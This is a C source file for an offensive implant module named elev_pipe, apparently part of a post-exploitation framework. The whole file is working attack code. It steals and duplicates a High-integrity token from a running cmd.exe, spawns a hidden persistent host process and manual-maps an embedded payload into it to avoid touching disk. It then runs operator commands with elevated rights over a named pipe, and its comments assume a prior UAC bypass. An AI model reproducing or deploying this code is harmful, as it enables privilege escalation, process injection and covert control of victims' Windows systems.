// elev_pipe — elevated command-execution core module.
//
// Discovers a High-IL process via Toolhelp32 (operator runs a UAC bypass
// first), dups its token into the elev store, then under scoped impersonation
// calls CreateProcessWithTokenW to launch a windowless persistent High-IL
// host and manual-maps the embedded elevsrv blob into it (syscall-backed).
// <cmd> is sent over \\.\pipe\amaris_yuri_is_kolibri; elevsrv's cmd.exe /c
// children inherit the host's High-IL process token -> real elevated exec.
//
// Nothing touches disk: elevsrv is a builder-embedded blob, manual-mapped.
// No staging files: the token is discovered live via Toolhelp32 each call.
//
// Includes prism.h (not module_interface.h) to avoid the MODULE_INFO typedef
// clash; entry symbols are hand-named to what the builder's builtin table
// expects.

#include "prism.h"
#include "elevsrv_blob.h"
#include <tlhelp32.h>

BOOL manual_map_in_remote(HANDLE hProc, const void* pe, DWORD pe_len, HANDLE* out_thread);

#define ELEV_PIPE_NAME        "\\\\.\\pipe\\amaris_yuri_is_kolibri"
#define ELEV_HOST_PROC        "cmd.exe"
#define ELEV_SEND_CONNECT_MS  5000
#define ELEV_HOST_CMDLINE     L"cmd.exe /c \"ping -n 99999999 -w 1 127.0.0.1\""
#define ELEV_HOST_ACCESS      (PROCESS_VM_OPERATION | PROCESS_VM_READ | \
                               PROCESS_VM_WRITE | PROCESS_CREATE_THREAD | \
                               PROCESS_QUERY_INFORMATION)

enum { MOD_OK = 0, MOD_FAIL = 1 };

static MODULE_INFO g_info = {
    .version = 1,
    .name = "elev_pipe",
    .description = "Elevated command execution via in-memory elevsrv over a named pipe"
};

static DWORD g_host_pid = 0;

// --- find a High-IL <proc> via Toolhelp32, return a dup'd primary token ---
static HANDLE find_high_il_token(const char* proc_name, DWORD* out_pid) {
    DWORD our_pid = GetCurrentProcessId();
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return NULL;
    PROCESSENTRY32W pe = { sizeof(pe) };
    WCHAR want[MAX_PATH];
    if (MultiByteToWideChar(CP_ACP, 0, proc_name, -1, want, MAX_PATH) <= 0) {
        CloseHandle(snap); return NULL;
    }
    HANDLE token = NULL;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (pe.th32ProcessID == our_pid) continue;
            if (_wcsicmp(pe.szExeFile, want) != 0) continue;
            HANDLE hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe.th32ProcessID);
            if (!hProc) continue;
            HANDLE hTok = NULL;
            if (!OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_QUERY, &hTok)) {
                CloseHandle(hProc); continue;
            }
            DWORD need = 0;
            GetTokenInformation(hTok, TokenIntegrityLevel, NULL, 0, &need);
            BYTE* buf = (BYTE*)HeapAlloc(GetProcessHeap(), 0, need);
            BOOL high = FALSE;
            if (buf && GetTokenInformation(hTok, TokenIntegrityLevel, buf, need, &need)) {
                TOKEN_MANDATORY_LABEL* tml = (TOKEN_MANDATORY_LABEL*)buf;
                DWORD sac = *GetSidSubAuthorityCount(tml->Label.Sid);
                high = (*GetSidSubAuthority(tml->Label.Sid, sac - 1) >= SECURITY_MANDATORY_HIGH_RID);
            }
            if (buf) HeapFree(GetProcessHeap(), 0, buf);
            if (high) {
                HANDLE dup = NULL;
                if (DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL, SecurityImpersonation,
                                     TokenPrimary, &dup)) {
                    token = dup;
                    if (out_pid) *out_pid = pe.th32ProcessID;
                }
            }
            CloseHandle(hTok);
            CloseHandle(hProc);
            if (token) break;
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return token;
}

static BOOL host_alive(DWORD pid) {
    if (!pid) return FALSE;
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!h) return FALSE;
    DWORD code = 0;
    BOOL alive = GetExitCodeProcess(h, &code) && code == STILL_ACTIVE;
    CloseHandle(h);
    return alive;
}

typedef BOOL (WINAPI *CreateProcessWithTokenW_t)(HANDLE, DWORD, LPCWSTR, LPWSTR,
    DWORD, LPVOID, LPCWSTR, LPSTARTUPINFOW, LPPROCESS_INFORMATION);

static CreateProcessWithTokenW_t resolve_cptw(void) {
    HMODULE m = GetModuleHandleA("kernel32.dll");
    CreateProcessWithTokenW_t f = m ? (CreateProcessWithTokenW_t)GetProcAddress(m, "CreateProcessWithTokenW") : NULL;
    if (!f) { m = GetModuleHandleA("advapi32.dll"); f = m ? (CreateProcessWithTokenW_t)GetProcAddress(m, "CreateProcessWithTokenW") : NULL; }
    return f;
}

// Scoped-impersonation callback: launch the High-IL host + manual-map elevsrv.
typedef struct { BOOL ok; DWORD pid; } LAUNCH_CTX;

static void launch_and_map_cb(void* p) {
    LAUNCH_CTX* c = (LAUNCH_CTX*)p;
    c->ok = FALSE;
    CreateProcessWithTokenW_t pCPTW = resolve_cptw();
    if (!pCPTW) return;
    HANDLE tok = prism_get_elevated_token();
    if (!tok) return;
    STARTUPINFOW si = { 0 }; si.cb = sizeof(si);
    PROCESS_INFORMATION pi = { 0 };
    wchar_t cmdline[] = ELEV_HOST_CMDLINE;
    if (!pCPTW(tok, 0, NULL, cmdline, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) return;
    HANDLE th = NULL;
    if (manual_map_in_remote(pi.hProcess, g_elevsrv, g_elevsrv_len, &th)) {
        c->ok = TRUE;
        c->pid = pi.dwProcessId;
        if (th) CloseHandle(th);
    }
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
}

static BOOL elev_pipe_setup(void) {
    if (g_host_pid && host_alive(g_host_pid)) return TRUE;
    if (g_elevsrv_len == 0) return FALSE;

    DWORD src_pid = 0;
    HANDLE tok = NULL;
    for (int attempt = 0; attempt < 12; attempt++) {
        tok = find_high_il_token(ELEV_HOST_PROC, &src_pid);
        if (tok) break;
        Sleep(5000);
    }
    if (!tok) return FALSE;
    prism_set_elevated_token(tok, src_pid);

    LAUNCH_CTX ctx = { FALSE, 0 };
    prism_with_elevated_token(launch_and_map_cb, &ctx);
    if (ctx.ok) g_host_pid = ctx.pid;
    return ctx.ok;
}

static DWORD elev_pipe_send(const char* cmd, PBYTE* out) {
    HANDLE h = INVALID_HANDLE_VALUE;
    for (DWORD i = 0; i < ELEV_SEND_CONNECT_MS / 100; i++) {
        h = CreateFileA(ELEV_PIPE_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
        if (h != INVALID_HANDLE_VALUE) break;
        if (!host_alive(g_host_pid)) return (DWORD)-1;
        Sleep(100);
    }
    if (h == INVALID_HANDLE_VALUE) return (DWORD)-1;
    DWORD cmdLen = (DWORD)lstrlenA(cmd), w = 0;
    if (!WriteFile(h, &cmdLen, sizeof(cmdLen), &w, NULL) || w != sizeof(cmdLen) ||
        (cmdLen && (!WriteFile(h, cmd, cmdLen, &w, NULL) || w != cmdLen))) {
        CloseHandle(h); return (DWORD)-1;
    }
    DWORD outLen = 0, got = 0;
    while (got < sizeof(outLen)) {
        DWORD r = 0;
        if (!ReadFile(h, ((BYTE*)&outLen) + got, sizeof(outLen) - got, &r, NULL) || r == 0) { CloseHandle(h); return (DWORD)-1; }
        got += r;
    }
    if (outLen == 0) { CloseHandle(h); *out = NULL; return 0; }
    if (outLen > 16 * 1024 * 1024) { CloseHandle(h); return (DWORD)-1; }
    BYTE* buf = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, outLen);
    if (!buf) { CloseHandle(h); return (DWORD)-1; }
    got = 0;
    while (got < outLen) {
        DWORD r = 0;
        if (!ReadFile(h, buf + got, outLen - got, &r, NULL) || r == 0) { HeapFree(GetProcessHeap(), 0, buf); CloseHandle(h); return (DWORD)-1; }
        got += r;
    }
    CloseHandle(h);
    *out = buf;
    return outLen;
}

MODULE_INFO* WINAPI elev_pipe_ModuleGetInfo(void) { return &g_info; }
void WINAPI elev_pipe_ModuleCleanup(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

DWORD WINAPI elev_pipe_ModuleEntry(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!elev_pipe_setup()) {
        const char msg[] = "elev_pipe: no High-IL token (run a UAC bypass first)\r\n";
        DWORD n = sizeof(msg) - 1;
        PBYTE b = (PBYTE)HeapAlloc(GetProcessHeap(), 0, n);
        if (b) CopyMemory(b, msg, n);
        *output = b; *output_len = n;
        return MOD_FAIL;
    }
    if (!args || args_len == 0) {
        const char msg[] = "elev_pipe: host ready. Send: elev_pipe <command>\r\n";
        DWORD n = sizeof(msg) - 1;
        PBYTE b = (PBYTE)HeapAlloc(GetProcessHeap(), 0, n);
        if (b) CopyMemory(b, msg, n);
        *output = b; *output_len = n;
        return MOD_OK;
    }
    DWORD cap = args_len < 65535 ? args_len : 65535;
    char* cmd = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, cap + 1);
    if (!cmd) return MOD_FAIL;
    CopyMemory(cmd, args, cap);
    PBYTE resp = NULL;
    DWORD rlen = elev_pipe_send(cmd, &resp);
    HeapFree(GetProcessHeap(), 0, cmd);
    if (rlen == (DWORD)-1) {
        g_host_pid = 0;
        const char msg[] = "elev_pipe: send failed (pipe unreachable)\r\n";
        DWORD n = sizeof(msg) - 1;
        PBYTE b = (PBYTE)HeapAlloc(GetProcessHeap(), 0, n);
        if (b) CopyMemory(b, msg, n);
        *output = b; *output_len = n;
        return MOD_FAIL;
    }
    *output = resp; *output_len = rlen;
    return MOD_OK;
}
